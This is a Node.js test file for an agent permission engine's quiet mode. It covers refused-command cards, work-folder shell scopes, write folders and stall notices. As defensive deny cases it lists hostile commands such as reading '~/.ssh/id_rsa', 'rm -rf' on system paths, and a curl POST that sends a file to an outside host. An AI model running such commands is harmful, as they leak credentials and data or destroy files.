test('a refused command becomes a need (allowedCommand) on the skipped record and a decision-box item; the click adds it to the policy and reopens the goal; unregisterable shapes show their reason', async t => {
  const w = await world(t);
  const run0 = w.engine.run(w.run.id);
  const dir = path.join(w.folder, 'tests');await mkdir(dir);
  const refusal = await quietApprove(w.engine, run0, { tool: 'Bash', input: { command: 'shasum -a 256 a.txt' } });
  assert.equal(refusal.allow, false);
  await quietApprove(w.engine, w.engine.run(w.run.id), { tool: 'Bash', input: { command: 'node --test tests/' } });
  await quietApprove(w.engine, w.engine.run(w.run.id), { tool: 'Bash', input: { command: 'node --test tests/ | cat' } });
  const kept = w.engine.run(w.run.id).quietDeniedAccess;
  assert.equal(kept.length, 3);
  assert.equal(kept[0].need.kind, 'allowedCommand');assert.match(kept[0].need.value, /\/shasum -a 256 a\.txt$/);assert.equal(kept[0].problem, null);
  assert.deepEqual(kept[1].need, { kind: 'shell', value: 'workFolder' });assert.match(kept[1].problem, /코드를 실행하게 하는 옵션/);assert.deepEqual(kept[2].need, { kind: 'shell', value: 'workFolder' });assert.match(kept[2].problem, /셸 문법/);      // 등록할 수 없는 명령은 사용자가 켤 수 있는 「작업 폴더 셸」을 제안한다
  const denied = w.store.where('meta', 'kind', 'quiet-decision').filter(r => r.decisionKind === 'access_denied');
  assert.match(denied[0].summary, /방해금지 정책에 없는 명령\(Bash\): shasum -a 256 a\.txt\. 결정함에서 허용하면/);
  const project = w.engine.store.get('projects', w.id);
  w.engine.quietSkipRun(project, w.engine.run(w.run.id), '필요한 권한: 승인이 필요한 도구가 거절됐습니다', 'access_denied');
  const row = w.store.where('meta', 'kind', 'quiet-decision').find(r => r.followUp === 'resume');
  assert.deepEqual(row.needs.map(n => n.kind), ['allowedCommand', 'shell']);assert.match(row.rationale, /정책에 더할 수 없는 요청 — .*코드를 실행하게 하는 옵션.*셸 문법/);
  const item = w.engine.decisions().items.find(i => i.kind === 'accessneed');
  assert.ok(item, 'the decision box has its own 필요한 접근 item, not a generic scope question');
  assert.match(item.summary, /명령 실행.*권한이 필요합니다/);assert.doesNotMatch(item.summary + item.title, /shasum|\//, 'no command or path in the title and summary');assert.match(item.detail, /자세히 보기:.*허용 명령|자세히 보기:.*명령 실행: .*shasum -a 256 a\.txt/);assert.match(item.options[0].label, /허용하고 다시 시작/);assert.match(item.detail, /허용하면:/);assert.match(item.detail, /허용하지 않으면:/);
  assert.deepEqual(item.options.map(o => o.id), ['addrestart', 'deny']);assert.match(item.options[1].label, /^거절 — .*카드를 닫습니다/);
  assert.equal(w.get().autonomyPolicy.allowedCommands?.length ?? 0, 0, 'nothing is added before the click');
  await w.engine.answerDecision({ id: item.id, option: 'addrestart' }, { actor: actorOf({ publicReq: false }) });
  assert.equal(w.get().autonomyPolicy.allowedCommands.length, 1);
  assert.equal(w.get().quietMode.enabled, true);
  assert.equal(w.engine.decisions().items.some(i => i.kind === 'accessneed'), false, 'handled items leave the box');
});
test('the "check the CLI permission settings" hint is replaced by the quiet wording on the skipped record and in the continuation reason', async t => {
  const w = await world(t);
  await quietApprove(w.engine, w.engine.run(w.run.id), { tool: 'Bash', input: { command: 'shasum -a 256 a.txt' } });
  w.engine.quietSkipRun(w.get(), w.engine.run(w.run.id), '필요한 권한: 승인이 필요한 도구가 거절됐습니다. CLI의 권한 설정을 확인하세요.', 'access_denied');
  const row = w.store.where('meta', 'kind', 'quiet-decision').find(r => r.followUp === 'resume');
  assert.doesNotMatch(row.summary, /CLI의 권한 설정/);assert.match(row.summary, /방해금지 정책에 없는 접근: shasum -a 256 a\.txt\. 결정함에서 허용하면 다시 시작합니다/);
});

// 결함 16·17: 등록할 수 없는 needs는 버튼 없이 이유와 다른 방법을 보여 주고, 총괄이 결정과 함께 올린 needs도 결정함 항목이 된다.
test('needs that cannot be registered show their reason and no button; needs a lead sent with an ordinary decision become items; the click closes the record', async t => {
  const w = await world(t);
  const extra = path.join(w.base, 'more');await mkdir(extra);
  const rec = entry => w.engine.recordQuietDecision(w.id, { decidedBy: 'lead', quietGeneration: w.get().quietMode.generation, review: [], evidence: [], ...entry });
  rec({ kind: 'scope_choice', followUp: 'confirm', summary: '범위 해석: 수정 지시로 진행', needs: [{ kind: 'allowedCommand', value: `${process.execPath} --test ${w.folder}/tests` }, { kind: 'modelCopy', value: '모델 파일 복사' }] });
  let items = w.engine.decisions().items.filter(i => i.kind === 'accessneed');
  assert.equal(items.length, 1);
  assert.equal(items[0].info, false);assert.deepEqual(items[0].options.map(o => o.id), ['ack'], 'no allow button, only an acknowledge button');assert.match(items[0].options[0].label, /^확인함 — 카드를 닫습니다/);
  assert.match(items[0].title, /^허용 목록에 올릴 수 없는 권한: /);assert.doesNotMatch(items[0].title + items[0].summary, /\/|--test/, 'no command or path in the title and summary');
  assert.match(items[0].detail, /자세히 보기:.*코드를 실행하게 하는 옵션/s);assert.match(items[0].detail, /앱이 허용 목록에 올리지 못합니다|정책에 더해지지 않습니다/);assert.match(items[0].detail, /운영자가 승인 사본/);
  rec({ kind: 'scope_choice', followUp: 'confirm', summary: '읽기 폴더 필요', needs: [{ kind: 'readFolder', value: extra }, { kind: 'allowedCommand', value: `${process.execPath} --test x` }] });
  items = w.engine.decisions().items.filter(i => i.kind === 'accessneed' && i.options.some(o => o.id === 'addrestart'));
  assert.equal(items.length, 1, 'a lead decision with addable needs gets its own item');assert.deepEqual(items[0].options.map(o => o.id), ['addrestart', 'deny']);
  assert.match(items[0].detail, /참고:|따로 처리/);
  await w.engine.answerDecision({ id: items[0].id, option: 'addrestart' }, { actor: actorOf({ publicReq: false }) });
  assert.ok((await w.engine.autonomyPolicyView(w.id)).policy.readFolders.includes(extra));
  assert.equal(w.engine.decisions().items.some(i => i.kind === 'accessneed' && i.options.some(o => o.id === 'addrestart')), false, 'closed after the click');
});

// 결함 32: 사용자가 켜는 「작업 폴더 셸」「추가 쓰기 폴더」「네트워크」「127.0.0.1 서버」(기본 꺼짐). 반드시 멈출 일은 그대로다.
test('work-folder shell is off by default; turned on it allows commands inside the folders, keeps the hard stops, and needs network / local server switched on separately', async t => {
  const w = await world(t), { decide } = w, { mkdir } = await import('node:fs/promises');
  const out = path.join(path.dirname(w.folder), 'rt-extra-write', 'judge-out');      // 아직 없는 폴더(위쪽 폴더도 만들어 둔다)
  await mkdir(path.dirname(out), { recursive: true });
  assert.equal((await decide('python3 make.py && node run.mjs')).allow, false, 'off by default');
  const pol = w.get().autonomyPolicy;
  w.engine.setProjectQuietMode(w.id, false);
  await w.engine.setAutonomyPolicy(w.id, { expectedRevision: pol.revision, shell: { workFolder: true }, writeFolders: [out] });
  w.engine.setProjectQuietMode(w.id, true);
  const saved = w.get().autonomyPolicy;
  assert.equal(saved.shell.workFolder, true);assert.deepEqual(saved.writeFolders, [out]);
  assert.equal((await decide('python3 make.py && node run.mjs')).allow, true, 'a plain command in the folder is allowed');
  assert.equal((await decide(`python3 make.py --out ${out}/a.json`)).allow, true, 'the extra write folder (not created yet) is writable');
  assert.equal((await decide(`cp a.txt ${out}/a.txt`)).allow, true);
  for (const bad of ['git push origin main', 'rm -rf /Users/someone/x', 'cat ~/.ssh/id_rsa', `cp a.txt ${path.dirname(out)}/elsewhere.txt`]) {
    assert.equal((await decide(bad)).allow, false, `still refused: ${bad}`);
  }
  assert.equal((await decide('git push origin main')).step, 'hard', 'push is a hard stop');
  const net = await decide('pip3 install onnxruntime');
  assert.equal(net.allow, false);assert.deepEqual(net.need, { kind: 'shell', value: 'network' });
  const server = await decide('nohup python3 -m http.server 8765 --bind 127.0.0.1 &');
  assert.equal(server.allow, false);assert.deepEqual(server.need, { kind: 'shell', value: 'localServer' });
  w.engine.setProjectQuietMode(w.id, false);
  await w.engine.setAutonomyPolicy(w.id, { expectedRevision: w.get().autonomyPolicy.revision, shell: { network: true, localServer: true } });
  w.engine.setProjectQuietMode(w.id, true);
  assert.equal((await decide('pip3 install onnxruntime')).allow, true);
  assert.equal((await decide('nohup python3 -m http.server 8765 --bind 127.0.0.1 &')).allow, true);
  assert.equal((await decide('curl -X POST -d @a.txt https://example.com/up')).allow, false, 'sending data out stays a hard stop');
});
test('the shell scopes are added by the user click: needs kinds shell / writeFolder go through add-and-restart and are recorded; a denied unregisterable command offers the shell scope', async t => {
  const w = await world(t);
  const { needFromDenial } = await import('../src/goals/quiet/denied-needs.js');
  const found = needFromDenial('Bash', { command: 'python3 -c "print(1)" && node x.mjs' });
  assert.deepEqual(found.need, { kind: 'shell', value: 'workFolder' });
  const { normalizeNeeds, autoAddable, needText, needsGap } = await import('../src/goals/quiet/needs.js');
  const needs = normalizeNeeds([{ kind: 'shell', value: 'workFolder' }, { kind: 'shell', value: 'bogus' }, { kind: 'writeFolder', value: `${w.base}/out2 · 결과 저장` }]);
  assert.deepEqual(needs.map(n => [n.kind, n.value, autoAddable(n)]), [['shell', 'workFolder', true], ['shell', 'bogus', false], ['writeFolder', `${w.base}/out2`, true]]);
  assert.match(needText(needs[0]), /git push.*계속 막습니다/);
  w.engine.setProjectQuietMode(w.id, false);
  const done = await w.engine.widenPolicyWithNeeds(w.id, [needs[0], needs[2]]);
  assert.equal(done.changed, true);
  assert.equal(w.get().autonomyPolicy.shell.workFolder, true);
  assert.deepEqual(w.get().autonomyPolicy.writeFolders, [`${w.base}/out2`].map(p => p));
  assert.equal(needsGap(w.get(), [needs[0], needs[2]]).length, 0, 'covered now');
});

// 결함 35·36: 고정 명령(allowedCommands)과 형식이 안 맞는 명령은 거절로 끝내지 않고 작업 폴더 셸 판정으로 넘어가며, 셸 명령(mkdir·cp·mv…)이 추가 쓰기 폴더를 쓸 수 있다.
test('shell scope: a node command that does not fit a pinned allowed entry falls through to the work-folder shell; mkdir/cp/mv into the write folder are allowed, outside is refused, push is a hard stop', async t => {
  const w = await world(t), { decide } = w, { mkdir, writeFile } = await import('node:fs/promises');
  const out = path.join(path.dirname(w.folder), 'rt-judge-out2'), pinned = path.join(w.base, 'ref', 'hash.mjs');
  await mkdir(out, { recursive: true });await writeFile(pinned, 'console.log(1)');await writeFile(path.join(w.folder, 'tool.mjs'), 'console.log(2)');
  const node = whichReal('node');
  w.engine.setProjectQuietMode(w.id, false);
  const pol = w.get().autonomyPolicy;
  await w.engine.setAutonomyPolicy(w.id, { expectedRevision: pol.revision, allowedCommands: [`${node} ${pinned}`], shell: { workFolder: true }, writeFolders: [out] });
  w.engine.setProjectQuietMode(w.id, true);
  assert.equal((await decide(`${node} ${path.join(w.folder, 'tool.mjs')} a b`)).allow, true, 'node <work folder script> <args> is allowed although a pinned node entry exists');
  assert.equal((await decide(`${node} ${pinned}`)).allow, true, 'the pinned entry itself still matches');
  for (const ok of [`mkdir -p ${out}/x`, `mkdir ${out}/y && cp a.txt ${out}/y/a.txt`, `mv a.txt ${out}/moved.txt`, `python3 -c "print(1)" > ${out}/log.txt`, `touch ${out}/t`, `cp ${w.folder}/a.txt ${out}/`]) {
    const d = await decide(ok);assert.equal(d.allow, true, `${ok} → ${d.message || d.step}`);
  }
  for (const bad of [`mkdir ${path.dirname(out)}/not-allowed`, `cp a.txt ${path.dirname(out)}/x.txt`, 'git push origin main', `rm -rf ${out}/x`]) assert.equal((await decide(bad)).allow, false, bad);
  assert.equal((await decide('git push origin main')).step, 'hard');
});
test('shell scope: mkdir of a write folder that does not exist yet (the folder itself and a child) is allowed', async t => {
  const w = await world(t), { decide } = w, { mkdir } = await import('node:fs/promises');
  const parent = path.join(w.base, 'ext'), out = path.join(parent, 'judge-new');
  await mkdir(parent, { recursive: true });
  w.engine.setProjectQuietMode(w.id, false);
  await w.engine.setAutonomyPolicy(w.id, { expectedRevision: w.get().autonomyPolicy.revision, shell: { workFolder: true }, writeFolders: [out] });
  w.engine.setProjectQuietMode(w.id, true);
  for (const ok of [`mkdir -p ${out}`, `mkdir ${out}`, `mkdir -p ${out}/a/b/c`, `mkdir -p "${out}/with space"`, `ls ${out}`]) {
    const d = await decide(ok);assert.equal(d.allow, true, `${ok} → ${d.message || d.step}`);
  }
  assert.equal((await decide(`ls -ld ${parent} ${out}`)).allow, false, 'listing the parent folder of a write folder stays outside the allowed folders (by design)');
});

// 결함 39: 작업 폴더 셸에서 쓰기 폴더 안 mkdir(인자 둘)·셸 변수·상대 경로(..)·glob이 거절돼 에이전트가 풀어 써야 했다.
test('work-folder shell judges real paths: multi-arg mkdir in the write folder, loop variables, cd + .. and globs are allowed; outside targets and unknown variables are refused with a concrete reason', async t => {
  const w = await world(t), { decide } = w, { mkdir } = await import('node:fs/promises');
  const out = path.join(path.dirname(w.folder), 'rt-extra-write39', 'judge-v4');
  await mkdir(path.join(out, 'out', 'a'), { recursive: true });await mkdir(path.join(w.folder, 'scripts'), { recursive: true });
  await writeFile(path.join(w.folder, 'scripts', 'idcheck.mjs'), '');
  const pol = w.get().autonomyPolicy;
  w.engine.setProjectQuietMode(w.id, false);
  await w.engine.setAutonomyPolicy(w.id, { expectedRevision: pol.revision, shell: { workFolder: true }, writeFolders: [out], readExclude: ['**/*sealed-eval*', '**/sealed-final*.jsonl'] });
  w.engine.setProjectQuietMode(w.id, true);
  const ok = [
    `mkdir -p ${out}/logs/a ${out}/logs/b`,
    `for k in a b; do node scripts/idcheck.mjs $k ${out}/out/$k-x.json; done`,
    `B='{"x":1}'; node scripts/idcheck.mjs "$B"`,
    `cd ${out}/out && cp a/x.txt ../y.txt && cd .. && node --check ${w.folder}/scripts/idcheck.mjs`,
    `shasum -a 256 ${out}/out/*/model.onnx`,
    `cat ${out}/out/*/x.json`,
    `mkdir -p ${out}/out/footprint && cat > ${out}/out/footprint/run.mjs <<'E'\nconsole.log(1);\nE`,
  ];
  for (const command of ok) { const d = await decide(command); assert.equal(d.allow, true, `${command} -> ${d.message}`); }
  const bad = [[`mkdir -p /Volumes/Data39/x`, /밖|outside/], [`rm -rf $X`, /./], [`cp a.txt ${out}/../elsewhere39.txt`, /밖/], [`for k in a; do rm -rf /usr/local/$k; done`, /./], [`for k in a; do rm -rf /tmp; done`, /./], [`cp a.txt $HOME/x`, /변수|밖/]];
  for (const [command, why] of bad) { const d = await decide(command); assert.equal(d.allow, false, command); assert.match(d.message, why, command); }
});

test('static shell expansion fills for-lists and literal assignments only; unknown variables stay', async () => {
  const { expandStaticShell } = await import('../src/goals/shell-static.js');
  assert.equal(expandStaticShell('for k in a b; do cp x/$k.json out/$k.json; done'), 'cp x/a.json out/a.json; cp x/b.json out/b.json');
  assert.equal(expandStaticShell(`B='{"x":1}'; curl -d "$B" u`), `B='{"x":1}'; curl -d '{"x":1}' u`);
  assert.equal(expandStaticShell('rm -rf $X'), 'rm -rf $X');
  assert.equal(expandStaticShell('for k in $(ls); do rm $k; done'), 'for k in $(ls); do rm $k; done', 'a computed list is not expanded');
  assert.equal(expandStaticShell('for k in /*; do rm -rf $k; done'), 'for k in /*; do rm -rf $k; done', 'globs in the list are not expanded');
});

// 결함 59: 맡긴 일을 모두 끝내고 쉬는 중(남은 일 없음)이나 사용자 결정을 기다리는 보류 계획은 경고가 아니라 안내다. 「멈춘 것으로 보임」은 진짜 막힘에만.
test('defect 59: rest and waiting are calm notices, only real stalls are warnings', async () => {
  const { stallLine, stallKind, renderStallNotes } = await import('../public/views/render-decisions.js');
  const quiet = { enabled: true };
  const rest = { name: '단어 빈도', quietMode: quiet, quietStall: { reason: '남은 일 없음', kind: 'rest' } };
  const waiting = { name: '분류 모델', quietMode: quiet, quietStall: { reason: '보류', kind: 'waiting' } };
  const stalled = { name: '막힘', quietMode: quiet, quietStall: { reason: '연속 무진척', kind: 'stall' } };
  const legacy = { name: '옛 서버', quietMode: quiet, quietStall: { reason: '연속 무진척' } };
  assert.match(stallLine(rest), /맡긴 일을 모두 끝내고 쉬는 중/);assert.doesNotMatch(stallLine(rest), /멈춘 것으로 보임/);
  assert.match(stallLine(waiting), /사용자 결정을 기다리고 있습니다/);
  assert.match(stallLine(stalled), /멈춘 것으로 보임: 연속 무진척/);assert.match(stallLine(legacy), /멈춘 것으로 보임/, 'a server that sends no kind keeps the old warning');
  assert.equal(stallKind(rest), 'rest');
  const calm = renderStallNotes([rest, waiting]);
  assert.doesNotMatch(calm, /role="alert"/);assert.match(calm, /role="status"/);assert.doesNotMatch(calm, /멈춘 것으로 보임/);
  const alert = renderStallNotes([rest, stalled]);
  assert.match(alert, /role="alert"[^]*연속 무진척/);assert.match(alert, /data-stall-info/);
});
test('defect 59 (server): the stall record carries the kind: 남은 일 없음 is rest, other idle reasons are stall, a held plan is waiting', async t => {
  const { quietDeferred } = await import('../src/goals/quiet/deferred.js');
  const put = [], engine = { now: () => 1000, store: { put: (table, row) => put.push(row) }, ...quietDeferred };
  const project = id => ({ id, quietMode: { enabled: true, state: 'idle', idleReason: id === 'a' ? '남은 일 없음' : '연속 무진척' } });
  const a = project('a'), b = project('b');
  engine.quietStallTick(a);engine.quietStallTick(b);
  assert.equal(a.quietStall.kind, 'rest');assert.equal(b.quietStall.kind, 'stall');
});

test('defect 59: a stall record created before the kind existed is reclassified as waiting while a held plan is the only thing left', async () => {
  const { quietDeferred } = await import('../src/goals/quiet/deferred.js');
  const puts = [], engine = { now: () => 5_000_000, store: { all: () => [], put: (table, row) => puts.push(row), hasDelivery: () => false }, quietLoopJobs: new Map(), ...quietDeferred };
  const project = { id: 'p', quietMode: { enabled: true, state: 'running', policyRevision: 1, generation: 1 }, intake: { planDeferred: { at: 1, policyRevision: 0 } }, quietStall: { since: 1, reason: '진행 중인 목표가 없고 보류된 계획만 남아 있습니다.', shown: true } };
  engine.quietDeferredTick(project);
  assert.equal(project.quietStall.kind, 'waiting');assert.ok(puts.length >= 1);
  project.quietStall.kind = 'waiting';puts.length = 0;engine.quietDeferredTick(project);assert.equal(puts.length, 0, 'nothing more to write once classified');
});

test('defect 60: denying a permission card changes no policy, closes the card (and its merged twins), leaves the stopped goal alone, and the same need raised again is a new card', async t => {
  const w = await world(t);
  await quietApprove(w.engine, w.engine.run(w.run.id), { tool: 'Bash', input: { command: 'shasum -a 256 a.txt' } });
  w.engine.quietSkipRun(w.get(), w.engine.run(w.run.id), '필요한 권한: 승인이 필요한 도구가 거절됐습니다', 'access_denied');
  const item = w.engine.decisions().items.find(i => i.kind === 'accessneed');
  assert.ok(item);const revisionBefore = w.get().autonomyPolicy.revision, commandsBefore = w.get().autonomyPolicy.allowedCommands?.length ?? 0, statusBefore = w.engine.run(w.run.id).status;
  await w.engine.answerDecision({ id: item.id, option: 'deny' }, { actor: actorOf({ publicReq: false }) });
  assert.equal(w.get().autonomyPolicy.revision, revisionBefore, 'the policy revision did not change');assert.equal(w.get().autonomyPolicy.allowedCommands?.length ?? 0, commandsBefore, 'nothing was added');
  assert.equal(w.engine.decisions().items.some(i => i.kind === 'accessneed'), false, 'the card is closed');
  assert.equal(w.engine.run(w.run.id).status, statusBefore, 'the stopped goal is left as it was');
  const record = w.store.where('meta', 'kind', 'quiet-decision').find(r => r.resolution?.action === 'needs_denied');assert.ok(record, 'the record says it was denied');
  assert.ok(w.store.events(0, 4000).some(e => e.kind === 'project.quiet_needs_denied'));
  // 같은 필요가 다시 올라오면 새 기록이라 새 카드
  w.engine.quietSkipRun(w.get(), w.engine.run(w.run.id), '필요한 권한: 승인이 필요한 도구가 거절됐습니다', 'access_denied');
  const again = w.engine.decisions().items.find(i => i.kind === 'accessneed');
  assert.ok(again && again.id !== item.id, 'the same need raised again is a new card');
});

test('the "cannot be added" information card has a acknowledge button that closes it, and closes by itself when the goal that made it has ended or been skipped', async t => {
  const w = await world(t);
  const rec = entry => w.engine.recordQuietDecision(w.id, { decidedBy: 'lead', quietGeneration: w.get().quietMode.generation, review: [], evidence: [], ...entry });
  rec({ kind: 'scope_choice', followUp: 'confirm', summary: '범위 해석', needs: [{ kind: 'modelCopy', value: '모델 파일 복사' }] });
  let item = w.engine.decisions().items.find(i => i.kind === 'accessneed');
  assert.ok(item);assert.deepEqual(item.options.map(o => o.id), ['ack']);
  const policyBefore = JSON.stringify(w.get().autonomyPolicy);
  await w.engine.answerDecision({ id: item.id, option: 'ack' }, { actor: actorOf({ publicReq: false }) });
  assert.equal(w.engine.decisions().items.some(i => i.kind === 'accessneed'), false, 'closed');assert.equal(JSON.stringify(w.get().autonomyPolicy), policyBefore, 'nothing changed');
  assert.ok(w.store.where('meta', 'kind', 'quiet-decision').some(r => r.resolution?.action === 'needs_acknowledged'));
  // 카드를 만든 목표가 끝났으면 저절로 닫힌다
  rec({ kind: 'skipped', followUp: 'none', runId: w.run.id, summary: '건너뜀', needs: [{ kind: 'modelCopy', value: '모델 파일 복사' }] });
  assert.ok(w.engine.decisions().items.some(i => i.kind === 'accessneed'), 'shown while the goal is open');
  const run = w.engine.run(w.run.id);run.status = 'skipped';w.store.put('runs', run);
  assert.equal(w.engine.decisions().items.some(i => i.kind === 'accessneed'), false, 'gone once the goal that made it is skipped');
});

// 분류 모델 사례: 할 일이 없고 보류한 계획만 남았는데 방해금지가 running으로 남아 같은 점검만 되풀이하던 문제
test('a quiet project with nothing to do and only a held plan rests with a waiting reason after the stall shows; with a loop candidate, a quiet loop job or an unshown stall it keeps running', async () => {
  const { quietDeferred, WAIT_REASON } = await import('../src/goals/quiet/deferred.js');
  const make = ({ candidates = [], shown = true, kind = 'waiting', job = false } = {}) => {
    const calls = { idle: [], puts: 0 };
    const engine = { now: () => 9_000_000, store: { all: () => [], put: () => { calls.puts++; }, hasDelivery: () => false }, quietLoopJobs: new Map(job ? [['p', {}]] : []),
      collectDecisionsShared: () => ({ items: [] }), quietLoopCandidates: () => candidates, quietIdle: (id, reason) => { calls.idle.push([id, reason]);return true; }, ...quietDeferred };
    const project = { id: 'p', quietMode: { enabled: true, state: 'running', policyRevision: 1, generation: 1 }, intake: { planDeferred: { at: 1, policyRevision: 0, reraised: { chat: true } } }, quietStall: { since: shown ? 1 : 8_999_000, reason: 'x', shown, kind } };
    engine.quietDeferredTick(project);return calls;
  };
  assert.deepEqual(make().idle, [['p', WAIT_REASON]], 'rests with the waiting reason');
  assert.deepEqual(make({ candidates: [{ id: 'c' }] }).idle, [], 'a loop candidate keeps it running');
  assert.deepEqual(make({ shown: false }).idle, [], 'not before the stall has been shown (10 minutes)');
  assert.deepEqual(make({ job: true }).idle, [], 'not while the loop is working');
  assert.deepEqual(make({ kind: undefined }).idle, [['p', WAIT_REASON]], 'a record from before the kind existed is reclassified as waiting first, then rests');
  // 쉬는 동안의 멈춤 표시는 waiting으로 분류된다
  const idleProject = { id: 'p', quietMode: { enabled: true, state: 'idle', idleReason: WAIT_REASON, policyRevision: 1, generation: 1 } };
  const e = { now: () => 1, store: { put() {} }, ...quietDeferred };e.quietStallTick(idleProject);
  assert.equal(idleProject.quietStall.kind, 'waiting');
});
test('store.hasDelivery answers "was there a delivery of this kind for the project after this time" without reading every delivery', async () => {
  const { Store } = await import('../src/core/store.js');
  const store = new Store();
  store.put('deliveries', { id: 'a', projectId: 'p', kind: 'user_chat', createdAt: 100, status: 'succeeded' });
  store.put('deliveries', { id: 'b', projectId: 'q', kind: 'user_chat', createdAt: 500, status: 'succeeded' });
  store.put('deliveries', { id: 'c', projectId: 'p', kind: 'work', createdAt: 900, status: 'succeeded' });
  assert.equal(store.hasDelivery({ projectId: 'p', kind: 'user_chat', after: 50 }), true);
  assert.equal(store.hasDelivery({ projectId: 'p', kind: 'user_chat', after: 100 }), false, 'strictly after');
  assert.equal(store.hasDelivery({ projectId: 'p', kind: 'work', after: 0 }), true);
  assert.equal(store.hasDelivery({ projectId: 'zz', kind: 'user_chat', after: 0 }), false);
  store.close();
});

// 결함 61: 정상 쉼(다음 일이 지금 없음)을 경고(멈춘 것으로 보임)로 만들던 길
test('defect 61: resting because no next goal exists now is a calm line shown at once (no warning after 10 minutes, no internal names); real fault rests keep the delayed warning with a plain sentence', async () => {
  const { quietDeferred, classifyIdle, STALL_MS, WAIT_REASON } = await import('../src/goals/quiet/deferred.js');
  const { stallLine, stallKind, renderStallNotes } = await import('../public/views/render-decisions.js');
  let clock = 1_000_000;
  const make = idleReason => ({ engine: { now: () => clock, store: { put() {} }, ...quietDeferred }, project: { id: 'p', name: '분류 모델', quietMode: { enabled: true, state: 'idle', idleReason, policyRevision: 1, generation: 1 } } });
  // 총괄의 next-goals 회신 원문(내부 이름 포함)이 쉼 이유로 붙은 경우
  const raw = '다음 목표가 비어 있어 확인이 필요합니다: 그 측정은 review-lead 쪽에서 돌리는 일이고 순서 평균은 바깥에서 기다립니다';
  const a = make(raw);a.engine.quietStallTick(a.project);
  assert.equal(a.project.quietStall.kind, 'idle');assert.equal(a.project.quietStall.shown, true, 'shown at once (a calm line)');
  assert.doesNotMatch(JSON.stringify(a.project.quietStall), /review-lead|측정/, 'the coordinator reply text is not carried into what the user reads');
  clock += STALL_MS + 1000;a.engine.quietStallTick(a.project);
  assert.equal(a.project.quietStall.kind, 'idle', 'still calm after 10 minutes: never becomes a warning');
  assert.match(stallLine(a.project), /지금 할 수 있는 다음 일이 없어 쉬는 중/);assert.doesNotMatch(stallLine(a.project), /멈춘 것으로 보임/);
  assert.doesNotMatch(renderStallNotes([a.project]), /role="alert"/);
  // 할 일이 없음(rest)·보류 계획(waiting)도 바로 보인다
  for (const [reason, kind] of [['남은 일 없음', 'rest'], [WAIT_REASON, 'waiting']]) { const x = make(reason);x.engine.quietStallTick(x.project);assert.equal(x.project.quietStall.kind, kind);assert.equal(x.project.quietStall.shown, true); }
  // 진짜 문제로 쉼: 경고는 10분 뒤에 보이고 문장은 앱이 정한 쉬운 말
  const f = make('연속 무진척');clock = 2_000_000;f.engine.quietStallTick(f.project);
  assert.equal(f.project.quietStall.kind, 'stall');assert.equal(f.project.quietStall.shown, false);
  clock += STALL_MS + 1000;f.engine.quietStallTick(f.project);assert.equal(f.project.quietStall.shown, true);
  assert.match(stallLine({ ...f.project }), /멈춘 것으로 보임: 진척 없는 목표가 이어져 쉬고 있습니다/);
  assert.deepEqual(['연속 무진척', '같은 실패 반복', '복구 한도', '남은 일 확인 실패', '남은 일 확인 의견 불일치'].map(r => classifyIdle(r).kind), Array(5).fill('stall'));
  assert.equal(classifyIdle('seat-name: 앱 연결 세션이라 방해금지 중 진행 불가').kind, 'stall');assert.equal(classifyIdle('알 수 없는 이유 review-lead').kind, 'stall');assert.doesNotMatch(classifyIdle('알 수 없는 이유 review-lead').text, /review-lead/);
  assert.equal(stallKind({ quietMode: { enabled: true }, quietStall: { kind: 'idle' } }), 'idle');
});
